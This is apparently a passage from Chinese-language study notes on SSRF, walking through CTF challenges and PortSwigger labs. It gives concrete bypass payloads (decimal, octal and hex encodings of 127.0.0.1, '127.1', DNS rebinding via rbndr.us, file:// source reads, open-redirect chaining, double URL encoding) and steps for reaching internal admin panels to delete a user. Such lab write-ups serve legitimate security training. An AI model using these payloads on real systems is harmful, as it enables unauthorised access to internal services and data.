首先把这四段数字给分别转成16进制，结果：73 ef d2 1a
然后把 73efd21a 这十六进制一起转换成8进制
记得访问的时候加0表示使用八进制(可以是一个0也可以是多个0 跟XSS中多加几个0来绕过过滤一样)，十六进制加0x

10.利用特殊地址

[http://0/](http://0.0.0.0/)

### 数字IP Bypass

```
这次ban掉了127以及172.不能使用点分十进制的IP了。但是又要访问127.0.0.1。该怎么办呢
```

![image-20240607063502134](./images/145.webp)

- 根据题目意思，ban掉了127和172
- 不能使用点分十进制访问127.0.0.1

那么我们就考虑用**进制转换**

#### 法一 进制转换

#### 十进制(连续)

```
http://2130706433/flag.php
```

![image-20240607063638631](./images/146.webp)

![image-20240607063649682](./images/147.webp)

#### 八进制

```
http://017700000001/flag.php
```

![image-20240607063735122](./images/148.webp)

![image-20240607063739155](./images/149.webp)

或者

```
http://0177.0000.0001/flag.php 不行
```

---

#### 十六进制

```
http://0x7F000001/flag.php
```

![image-20240607063922666](./images/150.webp)

![image-20240607063924052](./images/151.webp)

或

```
http://0x7F.0.0.1/flag.php 不行
```

或

```
http://0x7F.0x00.0x00.0x01/flag.php 不行
```

### 302跳转

```
SSRF中有个很重要的一点是请求可能会跟随302跳转，尝试利用这个来绕过对IP的检测访问到位于127.0.0.1的flag.php吧
```

![image-20240608152121396](./images/152.webp)

- 查看网页源代码`file:///var/www/html/index.php`

![image-20240608152325840](./images/153.webp)

```
<?php

error_reporting(0);

if (!isset($_REQUEST['url'])) {
    header("Location: /?url=_");
    exit;
}

$url = $_REQUEST['url'];

if (preg_match("/127|172|10|192/", $url)) {
    exit("hacker! Ban Intranet IP");
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_exec($ch);
curl_close($ch);
```

- 限制了127/172/10/192

可用`localhost`代替`127.0.0.1`

![image-20240608152154809](./images/154.webp)

![image-20240608152204144](./images/155.webp)

### DNS重绑定

```
关键词：DNS重绑定。剩下的自己来吧，也许附件中的链接能有些帮助
```

![image-20240608153021062](./images/156.webp)

#### 浅谈DNS重绑定

[浅谈DNS重绑定漏洞 - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/89426041)

---

- 进入环境，尝试访问`127.0.0.1/flag.php`

![image-20240608153111686](./images/157.webp)

- 通过file协议查看网页源代码`file:///var/www/html/index.php`

![image-20240608153150172](./images/158.webp)

```
<?php

error_reporting(0);

if (!isset($_REQUEST['url'])) {
    header("Location: /?url=_");
    exit;
}

$url = $_REQUEST['url'];

if (preg_match("/127|172|10|192/", $url)) {
    exit("hacker! Ban Intranet IP");
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_exec($ch);
curl_close($ch);
```

- emmm，跟上一题一样的黑名单，还是ban掉了`127|172|10|192`

#### ps

- 试了一下用localhost代替127.0.0.1
- 就拿到flag了。。。

![image-20240608153321221](./images/159.webp)

---

不过题目要求以`DNS重绑定`的方式绕过：

#### DNS 重绑定

- 通过[rbndr.us dns rebinding service](https://lock.cmpxchg8b.com/rebinder.html)网站设置DNS：

![image-20240608153631791](./images/160.webp)

- 使用生成的域名构造payload：

```
?url=7f000001.7f000002.rbndr.us/flag.php
```

![image-20240608153813385](./images/161.webp)

![image-20240608153819321](./images/162.webp)

- 成功拿到flag

---

![image-20240608154002567](./images/163.webp)

```
?url=7f000001.7f000005.rbndr.usv/flag.php
```

![image-20240608154054957](./images/164.webp)

- 同样也可以

## BurpSuite-Labs

### Lab-01 针对本地服务器的基本 SSRF

**针对本地服务器的基本 【SSRFBasic SSRF against the local server】**

> This lab has a stock check feature which fetches data from an internal system.
> 该实验室具有库存检查功能，可从内部系统获取数据。
>
> To solve the lab, change the stock check URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`.
> 要解决实验室问题，请更改库存检查 URL 以访问管理 `http://localhost/admin` 界面并删除用户 `carlos` 。

- 浏览并 `/admin` ，发现无法直接访问管理页面，不能直接删除carlos

![image-20240709154230123](./images/165.webp)

- 访问产品，单击“检查库存”，在 Burp Suite 中拦截请求，并将其发送到 Repeater。

![image-20240709154358394](./images/166.webp)

- 将 `stockApi` 参数中的 URL 更改为 `http://localhost/admin`

![image-20240709154452980](./images/167.webp)

-

![image-20240709154638489](./images/168.webp)

- 注意此处要进行URL编码
- 因为原先的http也是URL编码过的

![image-20240709154731504](./images/169.webp)

- 即可显示管理界面

![image-20240709154823740](./images/170.webp)

- 阅读 HTML 以标识要删除目标用户的 URL，即：

  ```
  http://localhost/admin/delete?username=carlos
  ```

![image-20240709154905054](./images/171.webp)

- 在 `stockApi` 参数中提交此 URL，以传递 SSRF 攻击。

![image-20240709154938829](./images/172.webp)

- 即可solve

![image-20240709155001629](./images/173.webp)

### Lab-02 针对另一个后端系统的基本 SSRF

**针对另一个后端系统的基本 SSRF 【Basic SSRF against another back-end system】**

> This lab has a stock check feature which fetches data from an internal system.
> 该实验室具有库存检查功能，可从内部系统获取数据。
>
> To solve the lab, use the stock check functionality to scan the internal `192.168.0.X` range for an admin interface on port 8080, then use it to delete the user `carlos`.
> 要解决实验室问题，请使用库存检查功能扫描内部 `192.168.0.X` 范围以查找端口 8080 上的管理界面，然后使用它删除用户 `carlos` 。

- Access lab,访问一个产品，点击“检查库存”，在 Burp Suite 中拦截请求，并将其发送给**Intruder**

![image-20240709155520282](./images/174.webp)

- 单击“清除§”，更改 `stockApi` 参数以 `http://192.168.0.1:8080/admin` 然后突出显示IP地址的最后一个八位字节（数字 `1` ），单击“添加§”。

![image-20240709155527245](./images/175.webp)

- 注意要URL编码，即`：`改为`%3a`
- 然后添加$

![image-20240709155559910](./images/176.webp)

- 切换到“有效负载”选项卡，将有效负载类型更改为“数字”
- 然后分别在“从”和“到”和“步骤”框中输入 1、300 和 1
- 开始攻击

![image-20240709155724232](./images/177.webp)

- 单击“状态”列，按状态代码升序排序
- 会看到一个状态为 200 的条目，显示管理界面

![image-20240709155845512](./images/178.webp)

- 然后就跟上一题一样，在HTML里找到url，修改参数 删去carlos
- 发送到Repeater进行操作

![image-20240709160037532](./images/179.webp)

- 路径更改 `stockApi` 为： `/admin/delete?username=carlos`

![image-20240709160100296](./images/180.webp)

- 即可解决

![image-20240709160224280](./images/181.webp)

![image-20240709160225758](./images/182.webp)

### Lab-03 带外检测的盲 SSRF

- 关于`collaborator`[Burp Collaborator-带外工具-CSDN博客](https://blog.csdn.net/wang_624/article/details/123172519)

**带外检测的盲 SSRF【Blind SSRF with out-of-band detection】**

> This site uses analytics software which fetches the URL specified in the Referer header when a product page is loaded.
> 本网站使用分析软件，该软件在加载产品页面时获取 **Referer** 标头中指定的 **URL**。
>
> To solve the lab, use this functionality to cause an HTTP request to the public Burp Collaborator server.
> 若要解决实验室问题，请使用此功能向公共 **Burp Collaborator** 服务器**发出 HTTP 请求**。

- 进入实验室，再访问产品，在 Burp Suite 中拦截请求，并将其发送到 Repeater
- **注意**：这里最好先用bp内置浏览器进入实验室，打开拦截后再点击访问产品
- 若直接把访问产品的url丢到内置浏览器里抓波，可能没有Referer

![image-20240709160929347](./images/183.webp)

- 打开Collaborator，复制到剪切板
- 将Referer的原始域替换为 Burp Collaborator 生成的域

![image-20240709161030741](./images/184.webp)

- 替换如下：

![image-20240709161219160](./images/185.webp)

![image-20240709161215402](./images/186.webp)

- 在Collaborator点击“立即轮询”

![image-20240709161441895](./images/187.webp)

- 后在Repeater发送请求

![image-20240709161425840](./images/188.webp)

- 即可解决实验室问题

### Lab-04 具有基于黑名单的输入滤波器的 SSRF

**具有基于黑名单的输入滤波器的 SSRF【SSRF with blacklist-based input filter】**

> This lab has a stock check feature which fetches data from an internal system.
> 该实验室具有库存检查功能，可从内部系统获取数据。
>
> To solve the lab, change the stock check URL to access the admin interface at `http://localhost/admin` and delete the user `carlos`.
> 要解决实验室问题，请更改库存检查 URL 以访问管理 `http://localhost/admin` 界面并删除用户 `carlos` 。
>
> The developer has deployed two weak anti-SSRF defenses that you will need to bypass.
> 开发人员部署了两个弱的反 SSRF 防御，您需要绕过它们。

- 尝试与第一关一样的做法，结果400，这是因为存在黑名单waf

![image-20240710112347068](./images/189.webp)

- 试着用进制转换`127.0.0.1`进行绕过，但是不行
- 想到有可能是admin也被过滤掉了
- 将`admin`进行一次URL编码

![image-20240710113209843](./images/190.webp)

- 还是不行，试着将`admin`二次编码

![image-20240710113350716](./images/191.webp)

- 开始有界面显示，但是不是管理员界面
- 说明`127.0.0.1`的过滤还是没能绕过

![image-20240710113751762](./images/192.webp)

- 将`127.0.0.1`用`127.1`替换【重点】
- 发现可以成功绕过黑名单

![image-20240710113716882](./images/193.webp)

- 再从HTML中找到url
- 删去`carlos`信息

![image-20240710191022489](./images/194.webp)

### Lab-05 通过开放重定向绕过

- 抓包拦截，尝试篡改该 `stockApi` 参数
- 发现无法使服务器直接向其他主机发出请求

![image-20240710201721871](./images/195.webp)

- 单击“下一个产品”

![image-20240710201403713](./images/196.webp)

- 观察该 `path` 参数是否被放置到重定向响应的 Location 标头中
- 从而导致打开`重定向`

![image-20240710201754783](./images/197.webp)

```
path=/product?productId=2
```

- 创建一个利用开放重定向漏洞的 URL
- 并重定向到管理界面，
- 将其馈送到库存检查器上的 `stockApi` 参数中：

  ```
  /product/nextProduct?currentProductId=1&path=http://192.168.0.12:8080/admin
  ```

![image-20240710210030849](./images/198.webp)

- 再删去carlos

![image-20240710210108225](./images/199.webp)

- 成功解决

![image-20240710210145782](./images/200.webp)

### Lab-06
